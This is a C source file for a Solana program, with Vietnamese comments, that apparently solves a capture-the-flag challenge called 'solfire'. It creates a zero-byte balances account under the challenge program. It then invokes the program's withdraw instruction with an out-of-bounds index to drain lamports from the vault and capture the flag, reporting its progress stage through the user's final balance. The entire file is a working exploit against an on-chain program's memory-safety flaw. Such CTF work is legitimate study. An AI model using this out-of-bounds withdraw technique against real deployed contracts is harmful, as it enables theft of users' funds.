// solfire — DIAGNOSTIC solve program.
//
// Harness KHÔNG gửi log về socket (chỉ in user/vault bal), nên bản này mã hoá "đã đi được
// tới bước nào" bằng số lamport cuối cùng của user: chương trình luôn return SUCCESS và
// chuyển (10-stage) lamports từ user sang vault => user bal = stage (xem bảng).
//
//   user bal 10    -> program không chạy được (ELF/loader/deserialize, hoặc tx bị reject)
//   user bal 9     -> stage 1: deserialize OK (ka_num=7, data_len=1)
//   user bal 8     -> stage 2: program_id == accounts[5].key
//   user bal 7     -> stage 3: sol_try_find_program_address(seed "A") chạy được
//   user bal 6     -> stage 4: balances account == PDA(["A"], solve)
//   user bal 4     -> stage 5: vault == PDA(["vault"], solfire) VÀ hệ thống đã tạo account
//   50003          -> stage 6: withdraw OOB thành công => FLAG
//
// (stage 5: user mất 1 lamport để tạo account => 10-1-5 = 4)
#include <solana_sdk.h>

#define BALANCE_INDEX 640u
#define WITHDRAW_AMOUNT 50000u

#define ACCT_CLOCK 0
#define ACCT_SYSTEM 1
#define ACCT_USER 2
#define ACCT_VAULT 3
#define ACCT_SOLFIRE 4
#define ACCT_SELF 5
#define ACCT_BALANCES 6

extern uint64_t entrypoint(const uint8_t *input) {
  SolAccountInfo accounts[8];
  SolParameters params = (SolParameters){.ka = accounts};
  uint64_t stage = 0;
  sol_log("solve-diag: entry");

  if (!sol_deserialize(input, &params, SOL_ARRAY_SIZE(accounts))) {
    sol_log("solve-diag: deserialize failed");
    return SUCCESS;  // user bal = 10
  }
  if (params.ka_num < 7 || params.data_len != 1) {
    sol_log("solve-diag: ka_num/data_len mismatch");
    return SUCCESS;
  }
  stage = 1;

  if (sol_memcmp(params.program_id->x, accounts[ACCT_SELF].key->x, SIZE_PUBKEY) != 0) {
    goto encode;
  }
  stage = 2;

  uint8_t seed_a[] = {'A'};
  SolSignerSeed balances_seed[] = {{seed_a, 1}};
  SolPubkey balances_pda;
  uint8_t balances_bump = 0;
  if (sol_try_find_program_address(balances_seed, 1, params.program_id, &balances_pda,
                                   &balances_bump) != SUCCESS) {
    goto encode;
  }
  stage = 3;
  if (sol_memcmp(balances_pda.x, accounts[ACCT_BALANCES].key->x, SIZE_PUBKEY) != 0) {
    goto encode;
  }
  stage = 4;

  uint8_t seed_vault[] = {'v', 'a', 'u', 'l', 't'};
  SolSignerSeed vault_seed[] = {{seed_vault, 5}};
  SolPubkey vault_pda;
  uint8_t vault_bump = 0;
  if (sol_try_find_program_address(vault_seed, 1, accounts[ACCT_SOLFIRE].key, &vault_pda,
                                   &vault_bump) != SUCCESS) {
    goto encode;
  }
  if (sol_memcmp(vault_pda.x, accounts[ACCT_VAULT].key->x, SIZE_PUBKEY) != 0) {
    goto encode;
  }

  // ---- stage 5: tạo account balances 0 byte, owner = solfire -----------------
  {
    uint8_t create_data[52];
    sol_memset(create_data, 0, sizeof(create_data));
    *(uint64_t *)(create_data + 4) = 1;
    *(uint64_t *)(create_data + 12) = 0;
    sol_memcpy(create_data + 20, accounts[ACCT_SOLFIRE].key->x, SIZE_PUBKEY);
    SolAccountMeta create_metas[2] = {
        {accounts[ACCT_USER].key, true, true},
        {accounts[ACCT_BALANCES].key, true, true},
    };
    SolInstruction create_ix = {accounts[ACCT_SYSTEM].key, create_metas, 2, create_data,
                                sizeof(create_data)};
    // invoke_signed cần seeds ĐẦY ĐỦ gồm bump (bump là seed byte cuối cùng) - thiếu bump
  // => "Could not create program address with signer seeds"
  uint8_t seed_a_bump[2] = {'A', balances_bump};
  SolSignerSeed balances_seed_signed[] = {{seed_a_bump, 2}};
  SolSignerSeeds balances_signers[] = {{balances_seed_signed, 1}};
    if (sol_invoke_signed(&create_ix, accounts, (int)params.ka_num, balances_signers, 1) !=
        SUCCESS) {
      goto encode;
    }
  }
  stage = 5;

  // ---- stage 6: withdraw OOB -------------------------------------------------
  {
    uint8_t wdata[16];
    sol_memset(wdata, 0, sizeof(wdata));
    *(uint32_t *)(wdata + 0) = 2;
    *(uint32_t *)(wdata + 4) = BALANCE_INDEX;
    *(uint32_t *)(wdata + 8) = WITHDRAW_AMOUNT;
    wdata[12] = vault_bump;
    SolAccountMeta w_metas[5] = {
        {accounts[ACCT_CLOCK].key, false, false},
        {accounts[ACCT_SYSTEM].key, false, false},
        {accounts[ACCT_BALANCES].key, true, false},
        {accounts[ACCT_USER].key, true, true},
        {accounts[ACCT_VAULT].key, true, false},
    };
    SolInstruction w_ix = {accounts[ACCT_SOLFIRE].key, w_metas, 5, wdata, sizeof(wdata)};
    SolSignerSeeds no_seeds[] = {{balances_seed, 0}};
    if (sol_invoke_signed(&w_ix, accounts, (int)params.ka_num, no_seeds, 0) != SUCCESS) {
      goto encode;
    }
  }
  stage = 6;

encode:
  // chuyển (10 - stage) lamports user -> vault => user bal = stage (10 = chưa chạy được gì)
  {
    uint64_t amount = 10 - stage;  // stage<=6 => 4..10
    uint8_t tdata[12];
    sol_memset(tdata, 0, sizeof(tdata));
    *(uint32_t *)(tdata + 0) = 2;       // SystemInstruction::Transfer
    *(uint64_t *)(tdata + 4) = amount;
    SolAccountMeta t_metas[2] = {
        {accounts[ACCT_USER].key, true, true},
        {accounts[ACCT_VAULT].key, true, false},
    };
    SolInstruction t_ix = {accounts[ACCT_SYSTEM].key, t_metas, 2, tdata, sizeof(tdata)};
    SolSignerSeeds no_signers[] = {{balances_seed, 0}};
    sol_invoke_signed(&t_ix, accounts, (int)params.ka_num, no_signers, 0);
    sol_log_64(0, 0, 0, 0, stage);
  }
  return SUCCESS;
}
